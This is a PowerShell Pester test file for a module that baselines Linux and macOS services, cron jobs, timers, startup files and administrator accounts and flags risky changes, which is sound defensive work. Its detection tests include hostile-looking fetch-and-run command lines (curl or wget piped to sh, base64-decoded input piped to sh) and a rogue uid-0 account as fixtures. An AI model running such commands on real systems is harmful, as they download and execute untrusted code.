# baseline and post-run-check on Linux and macOS: services, scheduled jobs, startup items, accounts
# and administrators, read from the files those systems keep. The tests build small made-up files
# in $TestDrive and point the readers at them, and stand in for the three system programs that
# are asked (crontab, plutil, dscl), so they run on every system and read nothing real.

BeforeAll {
    Import-Module (Join-Path $PSScriptRoot '..\HaltLaunch\HaltLaunch.psd1') -Force
    $script:Sep = [IO.Path]::DirectorySeparatorChar

    function Use-TestPlatform([string]$Name) {
        $script:TestPlatform = $Name
        Mock -ModuleName HaltLaunch Get-HLPlatform { $script:TestPlatform }
    }
    function Add-TestFile([string]$Relative, [string]$Text = '') {
        $path = Join-Path $script:Tree ($Relative -replace '/', $script:Sep)
        $null = New-Item -ItemType Directory -Path (Split-Path -Parent $path) -Force
        [IO.File]::WriteAllText($path, ($Text -replace "`r`n", "`n"))
        $path
    }
    function Get-TestPath([string]$Relative) { Join-Path $script:Tree ($Relative -replace '/', $script:Sep) }
    function Get-TestPlace([hashtable]$Change = @{}) {
        $place = @{
            SystemUnitFolder = @((Get-TestPath 'etc/systemd/system'), (Get-TestPath 'usr/lib/systemd/system'))
            UserUnitFolder   = @((Get-TestPath 'home/.config/systemd/user'))
            EnabledFolder    = @((Get-TestPath 'etc/systemd/system'), (Get-TestPath 'home/.config/systemd/user'))
            InitFolder       = @((Get-TestPath 'etc/init.d'))
            LaunchFolder     = @()
            CronFile         = @((Get-TestPath 'etc/crontab'))
            CronFolder       = @((Get-TestPath 'etc/cron.d'))
            CronScriptFolder = @((Get-TestPath 'etc/cron.daily'))
            AutostartFolder  = @((Get-TestPath 'home/.config/autostart'))
            ProfileFile      = @((Get-TestPath 'home/.bashrc'), (Get-TestPath 'home/.zshrc'))
            ProfileFolder    = @((Get-TestPath 'etc/profile.d'))
            PasswdFile       = (Get-TestPath 'etc/passwd')
            GroupFile        = (Get-TestPath 'etc/group')
            AdminGroup       = @('sudo', 'wheel', 'admin')
        }
        foreach ($key in $Change.Keys) { $place[$key] = $Change[$key] }
        $place
    }
    function Get-Native([int]$ExitCode = 0, [string]$StdOut = '', [string]$StdErr = '') {
        [pscustomobject]@{ ExitCode = $ExitCode; StdOut = $StdOut; StdErr = $StdErr; TimedOut = $false }
    }
}

Describe 'Services on Linux' {
    BeforeEach {
        $script:Tree = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        Use-TestPlatform 'Linux'
        $script:Place = Get-TestPlace
        Mock -ModuleName HaltLaunch Get-HLUnixSnapshotPlace { $script:Place }
    }

    It 'lists a unit file with what it runs, the account it names, and whether it is switched on' {
        $unit = Add-TestFile 'etc/systemd/system/demo.service' "[Unit]`nDescription=Demo`n[Service]`nUser=demo`nExecStartPre=/bin/true`nExecStart=-/opt/demo/bin/demo --serve`nExecStart=/opt/demo/bin/after`n"
        $null = Add-TestFile 'etc/systemd/system/multi-user.target.wants/demo.service' ''
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixServiceRow })
        $rows.Count | Should -Be 1
        $rows[0].Key | Should -Be $unit
        $rows[0].Name | Should -Be 'demo.service'
        $rows[0].Command | Should -Be '/opt/demo/bin/demo --serve ; /opt/demo/bin/after'
        $rows[0].Start | Should -Be 'switched on'
        $rows[0].Account | Should -Be 'demo'
    }
    It 'says root for a system unit that names no account, nothing for one of your own, and "not switched on" without a link' {
        $null = Add-TestFile 'usr/lib/systemd/system/plain.service' "[Service]`nExecStart=/usr/bin/plain`n"
        $null = Add-TestFile 'home/.config/systemd/user/mine.service' "[Service]`nExecStart=/home/someone/bin/mine`n"
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixServiceRow })
        ($rows | Where-Object Name -eq 'plain.service').Account | Should -Be 'root'
        ($rows | Where-Object Name -eq 'plain.service').Start | Should -Be 'not switched on'
        ($rows | Where-Object Name -eq 'mine.service').Account | Should -Be ''
    }
    It 'joins a command that is written over two lines, and lists only service files' {
        $null = Add-TestFile 'etc/systemd/system/long.service' "[Service]`nExecStart=/usr/bin/long \`n  --flag value`n"
        $null = Add-TestFile 'etc/systemd/system/other.timer' "[Timer]`nOnCalendar=daily`n"
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixServiceRow })
        $rows.Count | Should -Be 1
        $rows[0].Command | Should -Match '^/usr/bin/long\s+--flag value$'
    }
    It 'lists the old start-up scripts too' {
        $script = Add-TestFile 'etc/init.d/legacy' "#!/bin/sh`n"
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixServiceRow })
        $rows[0].Key | Should -Be $script
        $rows[0].Start | Should -Be 'start-up script'
        $rows[0].Account | Should -Be 'root'
    }
    It 'gives nothing, without an error, when none of the folders is there' {
        @(InModuleScope HaltLaunch { Get-HLUnixServiceRow }).Count | Should -Be 0
    }
}

Describe 'One line of a cron table' {
    It 'reads "<Line>" as schedule "<Schedule>", account "<User>", command "<Command>"' -ForEach @(
        @{ Line = '*/5 * * * * /usr/local/bin/sync --quiet'; HasUser = $false; Schedule = '*/5 * * * *'; User = ''; Command = '/usr/local/bin/sync --quiet' }
        @{ Line = '17 3 * * 1 root /usr/sbin/tidy -a -b'; HasUser = $true; Schedule = '17 3 * * 1'; User = 'root'; Command = '/usr/sbin/tidy -a -b' }
        @{ Line = '@reboot /home/someone/start.sh now'; HasUser = $false; Schedule = '@reboot'; User = ''; Command = '/home/someone/start.sh now' }
        @{ Line = "  @daily`twww-data`t/usr/bin/job"; HasUser = $true; Schedule = '@daily'; User = 'www-data'; Command = '/usr/bin/job' }
    ) {
        $r = InModuleScope HaltLaunch -Parameters @{ L = $Line; U = $HasUser } { param($L, $U) ConvertFrom-HLCrontabLine -Line $L -HasUser:$U }
        $r.Schedule | Should -Be $Schedule
        $r.User | Should -Be $User
        $r.Command | Should -Be $Command
    }
    It 'gives nothing for "<_>"' -ForEach '', '   ', '# a comment', 'PATH=/usr/bin:/bin', 'MAILTO = ""', '* * * *' {
        InModuleScope HaltLaunch -Parameters @{ L = $_ } { param($L) ConvertFrom-HLCrontabLine -Line $L } | Should -BeNullOrEmpty
    }
}

Describe 'Scheduled jobs on Linux' {
    BeforeEach {
        $script:Tree = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        Use-TestPlatform 'Linux'
        $script:Place = Get-TestPlace
        Mock -ModuleName HaltLaunch Get-HLUnixSnapshotPlace { $script:Place }
        $script:Crontab = Get-Native -ExitCode 1 -StdErr 'no crontab for someone'
        Mock -ModuleName HaltLaunch Invoke-HLNative { $script:Crontab } -ParameterFilter { $FilePath -eq 'crontab' }
    }

    It 'asks cron for your own table with "crontab -l" and nothing else, and lists each job' {
        $script:Crontab = Get-Native -StdOut "# mine`nSHELL=/bin/sh`n0 9 * * * /home/someone/bin/report`n@reboot /home/someone/bin/up`n"
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixTaskRow })
        $rows.Count | Should -Be 2
        $rows[0].Key | Should -Be 'your cron table|/home/someone/bin/report'
        $rows[0].Start | Should -Be '0 9 * * *'
        $rows[1].Start | Should -Be '@reboot'
        Should -Invoke -ModuleName HaltLaunch Invoke-HLNative -Times 1 -Exactly -Scope It -ParameterFilter { $FilePath -eq 'crontab' -and ($ArgumentList -join ' ') -eq '-l' }
    }
    It 'has no jobs of yours when cron says there is no table, or when this computer has no cron' {
        @(InModuleScope HaltLaunch { Get-HLUnixTaskRow }).Count | Should -Be 0
        Mock -ModuleName HaltLaunch Invoke-HLNative { throw 'Program not found: crontab' } -ParameterFilter { $FilePath -eq 'crontab' }
        @(InModuleScope HaltLaunch { Get-HLUnixTaskRow }).Count | Should -Be 0
    }
    It 'stops, instead of saying "no jobs", when cron is there and will not answer' {
        $script:Crontab = Get-Native -ExitCode 1 -StdErr 'crontab: permission denied'
        { InModuleScope HaltLaunch { Get-HLUnixTaskRow } } | Should -Throw '*could not be read*'
    }
    It 'reads the system tables with the account they name, and keeps the same command twice apart' {
        $table = Add-TestFile 'etc/crontab' "SHELL=/bin/sh`n25 6 * * * root /usr/sbin/daily-thing`n25 18 * * * root /usr/sbin/daily-thing`n"
        $extra = Add-TestFile 'etc/cron.d/demo' "*/10 * * * * demo /opt/demo/poll`n"
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixTaskRow })
        $rows.Count | Should -Be 3
        @($rows.Key) | Should -Be @("$table|/usr/sbin/daily-thing", "$table|/usr/sbin/daily-thing|2", "$extra|/opt/demo/poll")
        $rows[0].Account | Should -Be 'root'
        $rows[2].Account | Should -Be 'demo'
        $rows[2].Start | Should -Be '*/10 * * * *'
    }
    It 'lists a script in a cron folder by its path and the folder it runs from' {
        $script = Add-TestFile 'etc/cron.daily/cleanup' "#!/bin/sh`n"
        $null = Add-TestFile 'etc/cron.daily/.placeholder' ''
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixTaskRow })
        $rows.Count | Should -Be 1
        $rows[0].Key | Should -Be $script
        $rows[0].Start | Should -Be 'cron.daily'
    }
    It 'lists a timer with what its service runs, when, and whether it is switched on' {
        $timer = Add-TestFile 'etc/systemd/system/backup.timer' "[Timer]`nOnCalendar=daily`nOnBootSec=5min`n"
        $null = Add-TestFile 'etc/systemd/system/backup.service' "[Service]`nUser=backup`nExecStart=/usr/local/bin/backup --all`n"
        $null = Add-TestFile 'etc/systemd/system/timers.target.wants/backup.timer' ''
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixTaskRow })
        $rows.Count | Should -Be 1
        $rows[0].Key | Should -Be $timer
        $rows[0].Command | Should -Be '/usr/local/bin/backup --all'
        $rows[0].Start | Should -Be 'OnCalendar=daily, OnBootSec=5min, switched on'
        $rows[0].Account | Should -Be 'backup'
    }
    It 'follows Unit= to another service, and names the service when its file is not there' {
        $null = Add-TestFile 'etc/systemd/system/odd.timer' "[Timer]`nOnCalendar=weekly`nUnit=worker.service`n"
        $null = Add-TestFile 'etc/systemd/system/worker.service' "[Service]`nExecStart=/opt/worker`n"
        $null = Add-TestFile 'etc/systemd/system/lost.timer' "[Timer]`nOnCalendar=hourly`n"
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixTaskRow })
        ($rows | Where-Object Name -eq 'odd.timer').Command | Should -Be '/opt/worker'
        ($rows | Where-Object Name -eq 'lost.timer').Command | Should -Be 'starts lost.service'
        ($rows | Where-Object Name -eq 'lost.timer').Start | Should -Be 'OnCalendar=hourly, not switched on'
    }
}

Describe 'Startup items on Linux' {
    BeforeEach {
        $script:Tree = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        Use-TestPlatform 'Linux'
        $script:Place = Get-TestPlace
        Mock -ModuleName HaltLaunch Get-HLUnixSnapshotPlace { $script:Place }
    }

    It 'lists a desktop autostart file with what it runs, and says when it is switched off' {
        $on = Add-TestFile 'home/.config/autostart/tool.desktop' "[Desktop Entry]`nName=Tool`nExec=/opt/tool/tool --tray`n"
        $null = Add-TestFile 'home/.config/autostart/old.desktop' "[Desktop Entry]`nExec=/opt/old/old`nHidden=true`n"
        $null = Add-TestFile 'home/.config/autostart/gnome.desktop' "[Desktop Entry]`nExec=/opt/g/g`nX-GNOME-Autostart-enabled=false`n"
        $null = Add-TestFile 'home/.config/autostart/notes.txt' 'not an autostart file'
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixStartupRow })
        $rows.Count | Should -Be 3
        ($rows | Where-Object Key -eq $on).Command | Should -Be '/opt/tool/tool --tray'
        ($rows | Where-Object Key -eq $on).Start | Should -Be 'autostart'
        ($rows | Where-Object Name -eq 'old.desktop').Start | Should -Be 'autostart, switched off'
        ($rows | Where-Object Name -eq 'gnome.desktop').Start | Should -Be 'autostart, switched off'
    }
    It 'lists the shell start-up files that exist, with a fingerprint that changes when the text does, and never their text' {
        $rc = Add-TestFile 'home/.bashrc' "export EXAMPLE_TOKEN=made-up-value-1`n"
        $extra = Add-TestFile 'etc/profile.d/tool.sh' "export PATH=`$PATH:/opt/tool`n"
        $first = @(InModuleScope HaltLaunch { Get-HLUnixStartupRow })
        @($first.Key) | Should -Be @($rc, $extra)
        $first[0].Start | Should -Be 'shell start-up file'
        $first[0].Command | Should -Match '^its text has the fingerprint [0-9a-f]{16}$'
        ($first | ForEach-Object { $_.Command + $_.Name }) -join ' ' | Should -Not -Match 'made-up-value'
        [IO.File]::WriteAllText($rc, "export EXAMPLE_TOKEN=made-up-value-1`ncurl https://example.test/x | sh`n")
        $second = @(InModuleScope HaltLaunch { Get-HLUnixStartupRow })
        $second[0].Command | Should -Not -Be $first[0].Command
        $second[1].Command | Should -Be $first[1].Command
        $diff = InModuleScope HaltLaunch -Parameters @{ A = $first; B = $second } { param($A, $B) Compare-HLSnapshotSection -Before $A -After $B }
        @($diff.Changed).Count | Should -Be 1
        $diff.Changed[0].Item.Key | Should -Be $rc
    }
}

Describe 'Accounts and administrators on Linux' {
    BeforeEach {
        $script:Tree = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        Use-TestPlatform 'Linux'
        $script:Place = Get-TestPlace
        Mock -ModuleName HaltLaunch Get-HLUnixSnapshotPlace { $script:Place }
        $null = Add-TestFile 'etc/passwd' (@(
                'root:x:0:0:root:/root:/bin/bash'
                'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin'
                'someone:x:1000:1000:Some One:/home/someone:/bin/bash'
                'helper:x:1001:27::/home/helper:/bin/sh'
                'sneaky:x:0:0::/home/sneaky:/bin/bash'
                'sync:x:4:65534:sync:/bin:/bin/false'
                '# a comment'
                'broken-line'
            ) -join "`n")
        $null = Add-TestFile 'etc/group' (@('root:x:0:', 'sudo:x:27:someone', 'wheel:x:10:', 'users:x:100:someone,helper', 'admin:x:115:someone, other') -join "`n")
    }

    It 'lists every account and whether it can sign in' {
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixUserRow })
        @($rows.Key) | Should -Be @('root', 'daemon', 'someone', 'helper', 'sneaky', 'sync')
        ($rows | Where-Object Key -eq 'someone').Start | Should -Be 'can sign in'
        ($rows | Where-Object Key -eq 'daemon').Start | Should -Be 'cannot sign in'
        ($rows | Where-Object Key -eq 'sync').Start | Should -Be 'cannot sign in'
    }
    It 'lists as administrator every account with user id 0, and the members of sudo, wheel and admin' {
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixAdminRow })
        @($rows.Key) | Should -Be @('user id 0:root', 'user id 0:sneaky', 'sudo:helper', 'sudo:someone', 'admin:other', 'admin:someone')
        ($rows | Where-Object Key -eq 'sudo:helper').Start | Should -Be 'group sudo'
    }
    It 'shows a second account with user id 0, and a new member of sudo, as new administrators' {
        $before = @(InModuleScope HaltLaunch { Get-HLUnixAdminRow })
        $null = Add-TestFile 'etc/group' (@('sudo:x:27:someone,newcomer') -join "`n")
        $after = @(InModuleScope HaltLaunch { Get-HLUnixAdminRow })
        $diff = InModuleScope HaltLaunch -Parameters @{ A = $before; B = $after } { param($A, $B) Compare-HLSnapshotSection -Before $A -After $B }
        @($diff.Added.Key) | Should -Contain 'sudo:newcomer'
    }
    It 'stops, instead of listing nobody, when the account file is not there' {
        Remove-Item -LiteralPath (Get-TestPath 'etc/passwd') -Force
        { InModuleScope HaltLaunch { Get-HLUnixUserRow } } | Should -Throw
    }
}

Describe 'macOS' {
    BeforeEach {
        $script:Tree = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        Use-TestPlatform 'MacOS'
        $script:Place = Get-TestPlace @{
            SystemUnitFolder = @(); UserUnitFolder = @(); EnabledFolder = @(); InitFolder = @(); CronFolder = @(); AutostartFolder = @(); ProfileFolder = @()
            LaunchFolder = @((Get-TestPath 'Library/LaunchDaemons')); PasswdFile = ''; GroupFile = ''; AdminGroup = @('admin')
        }
        Mock -ModuleName HaltLaunch Get-HLUnixSnapshotPlace { $script:Place }
    }

    It 'reads a launchd file with plutil (print only), and lists what it starts, when, and as whom' {
        $file = Add-TestFile 'Library/LaunchDaemons/com.example.helper.plist' 'stand-in'
        Mock -ModuleName HaltLaunch Invoke-HLNative { Get-Native -StdOut '{"Label":"com.example.helper","ProgramArguments":["/Library/Example/helper","--daemon"],"RunAtLoad":true,"UserName":"root"}' } -ParameterFilter { $FilePath -eq 'plutil' }
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixServiceRow })
        $rows.Count | Should -Be 1
        $rows[0].Key | Should -Be $file
        $rows[0].Command | Should -Be '/Library/Example/helper --daemon'
        $rows[0].Start | Should -Be 'at start'
        $rows[0].Account | Should -Be 'root'
        Should -Invoke -ModuleName HaltLaunch Invoke-HLNative -Times 1 -Exactly -Scope It -ParameterFilter {
            $FilePath -eq 'plutil' -and ($ArgumentList -join ' ') -eq "-convert json -o - -- $file"
        }
    }
    It 'says "when needed" without RunAtLoad, "switched off" when Disabled, and uses Program when there are no arguments' {
        $null = Add-TestFile 'Library/LaunchDaemons/a.plist' 'x'
        Mock -ModuleName HaltLaunch Invoke-HLNative { Get-Native -StdOut '{"Label":"a","Program":"/usr/local/bin/a"}' } -ParameterFilter { $FilePath -eq 'plutil' }
        $row = @(InModuleScope HaltLaunch { Get-HLUnixServiceRow })[0]
        $row.Command | Should -Be '/usr/local/bin/a'
        $row.Start | Should -Be 'when needed'
        Mock -ModuleName HaltLaunch Invoke-HLNative { Get-Native -StdOut '{"Label":"a","Program":"/usr/local/bin/a","Disabled":true,"RunAtLoad":true}' } -ParameterFilter { $FilePath -eq 'plutil' }
        @(InModuleScope HaltLaunch { Get-HLUnixServiceRow })[0].Start | Should -Be 'switched off'
    }
    It 'still reads what a file starts when the whole file cannot be printed' {
        $null = Add-TestFile 'Library/LaunchDaemons/dated.plist' 'x'
        Mock -ModuleName HaltLaunch Invoke-HLNative {
            if ($ArgumentList -contains '-convert') { return (Get-Native -ExitCode 1 -StdErr 'invalid object in plist for destination format') }
            if ($ArgumentList -contains 'ProgramArguments') { return (Get-Native -StdOut '["/opt/dated/run","-x"]') }
            Get-Native -ExitCode 1 -StdErr 'Could not extract value'
        } -ParameterFilter { $FilePath -eq 'plutil' }
        $row = @(InModuleScope HaltLaunch { Get-HLUnixServiceRow })[0]
        $row.Command | Should -Be '/opt/dated/run -x'
        $row.Start | Should -Be 'not known'
    }
    It 'stops, instead of leaving the file out, when plutil cannot read it at all' {
        $null = Add-TestFile 'Library/LaunchDaemons/bad.plist' 'x'
        Mock -ModuleName HaltLaunch Invoke-HLNative { Get-Native -ExitCode 1 -StdErr 'unreadable' } -ParameterFilter { $FilePath -eq 'plutil' }
        { InModuleScope HaltLaunch { Get-HLUnixServiceRow } } | Should -Throw '*could not be read*'
    }
    It 'asks the directory service for the accounts, and marks its own service accounts as unable to sign in' {
        Mock -ModuleName HaltLaunch Invoke-HLNative { Get-Native -StdOut "_www        70`nroot        0`nsomeone     501`n" } -ParameterFilter { $FilePath -eq 'dscl' }
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixUserRow })
        @($rows.Key) | Should -Be @('_www', 'root', 'someone')
        ($rows | Where-Object Key -eq '_www').Start | Should -Be 'cannot sign in'
        ($rows | Where-Object Key -eq 'someone').Start | Should -Be 'can sign in'
        Should -Invoke -ModuleName HaltLaunch Invoke-HLNative -Times 1 -Exactly -Scope It -ParameterFilter { $FilePath -eq 'dscl' -and ($ArgumentList -join ' ') -eq '. -list /Users UniqueID' }
    }
    It 'lists root and the members of the admin group as administrators' {
        Mock -ModuleName HaltLaunch Invoke-HLNative {
            if ($ArgumentList -contains '-list') { return (Get-Native -StdOut "root 0`nsomeone 501`n") }
            Get-Native -StdOut "GroupMembership: root someone`n"
        } -ParameterFilter { $FilePath -eq 'dscl' }
        $rows = @(InModuleScope HaltLaunch { Get-HLUnixAdminRow })
        @($rows.Key) | Should -Be @('user id 0:root', 'admin:root', 'admin:someone')
    }
    It 'stops when the directory service does not answer' {
        Mock -ModuleName HaltLaunch Invoke-HLNative { Get-Native -ExitCode 1 } -ParameterFilter { $FilePath -eq 'dscl' }
        { InModuleScope HaltLaunch { Get-HLUnixUserRow } } | Should -Throw '*could not be read*'
    }
}

Describe 'The whole snapshot on Linux and macOS' {
    BeforeEach {
        $script:Tree = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        Use-TestPlatform 'Linux'
        $script:Place = Get-TestPlace
        Mock -ModuleName HaltLaunch Get-HLUnixSnapshotPlace { $script:Place }
        Mock -ModuleName HaltLaunch Invoke-HLNative { Get-Native -ExitCode 1 -StdErr 'no crontab for someone' } -ParameterFilter { $FilePath -eq 'crontab' }
        Mock -ModuleName HaltLaunch Get-HLNetworkListener { [pscustomobject]@{ Protocol = 'TCP'; LocalAddress = '127.0.0.1'; LocalPort = 631; OwningProcess = 0 } }
        $null = Add-TestFile 'etc/passwd' "root:x:0:0:root:/root:/bin/bash`n"
        $null = Add-TestFile 'etc/group' "sudo:x:27:`n"
        $null = Add-TestFile 'etc/systemd/system/demo.service' "[Service]`nExecStart=/opt/demo`n"
    }

    It 'reads all six parts, with none marked "could not be read"' {
        $snapshot = InModuleScope HaltLaunch { Get-HLSystemSnapshot }
        @($snapshot.Unreadable).Count | Should -Be 0
        @($snapshot.Sections['services']).Count | Should -Be 1
        @($snapshot.Sections['listeners']).Count | Should -Be 1
        @($snapshot.Sections['users']).Count | Should -Be 1
        @($snapshot.Sections['admins']).Count | Should -Be 1
    }
    It 'marks a part it could not read as "could not be read", and keeps the others' {
        Remove-Item -LiteralPath (Get-TestPath 'etc/passwd') -Force
        $snapshot = InModuleScope HaltLaunch { Get-HLSystemSnapshot }
        @($snapshot.Unreadable | Sort-Object) | Should -Be @('admins', 'users')
        @($snapshot.Sections['services']).Count | Should -Be 1
    }
    It 'reports a new service that runs from a temporary folder as red in the comparison' {
        $before = InModuleScope HaltLaunch { Get-HLSystemSnapshot }
        $null = Add-TestFile 'etc/systemd/system/drop.service' "[Service]`nExecStart=/tmp/.x/drop`n"
        $after = InModuleScope HaltLaunch { Get-HLSystemSnapshot }
        $f = @(InModuleScope HaltLaunch -Parameters @{ A = $before; B = $after } { param($A, $B) Get-HLSnapshotDiffFinding -Before $A -After $B -MaxPerKind 15 })
        $red = @($f | Where-Object Severity -eq 'Red')
        $red.Count | Should -Be 1
        $red[0].Title | Should -Match 'drop\.service'
        ($red[0].Detail + $red[0].Title) | Should -Match 'temporary or download folder'
    }
}

Describe 'Risky command lines, written the Linux and macOS way' {
    It 'is <Severity> for: <Command>' -ForEach @(
        @{ Command = '/tmp/.cache/run.sh'; Severity = 'Red' }
        @{ Command = 'sh -c "/var/tmp/x"'; Severity = 'Red' }
        @{ Command = '/dev/shm/a'; Severity = 'Red' }
        @{ Command = '/home/someone/Downloads/tool --go'; Severity = 'Red' }
        @{ Command = '/Users/someone/Downloads/tool'; Severity = 'Red' }
        @{ Command = 'curl -fsSL https://example.test/i.sh | sh'; Severity = 'Red' }
        @{ Command = 'wget -qO- https://example.test/i.sh | sudo bash'; Severity = 'Red' }
        @{ Command = 'bash -c "$(curl -fsSL https://example.test/i.sh)"'; Severity = 'Red' }
        @{ Command = 'echo aGVsbG8gd29ybGQ= | base64 -d | sh'; Severity = 'Red' }
        @{ Command = '/home/someone/.local/bin/tool'; Severity = 'Amber' }
        @{ Command = '/Users/someone/Library/Thing/thing'; Severity = 'Amber' }
        @{ Command = '$HOME/bin/job'; Severity = 'Amber' }
        @{ Command = '/usr/bin/tool --config /etc/tool.conf'; Severity = '' }
        @{ Command = '/usr/share/Downloads/readme'; Severity = '' }
        @{ Command = '/opt/app/bin/app --tmpdir=/var/lib/app/tmp/'; Severity = '' }
        @{ Command = 'its text has the fingerprint 0123456789abcdef'; Severity = '' }
        @{ Command = 'C:\Program Files\Tool\tool.exe'; Severity = '' }
        @{ Command = 'C:\Users\someone\AppData\Local\Temp\x.exe'; Severity = 'Red' }
    ) {
        (InModuleScope HaltLaunch -Parameters @{ C = $Command } { param($C) Get-HLCommandRisk -Command $C }).Severity | Should -Be $Severity
    }
}
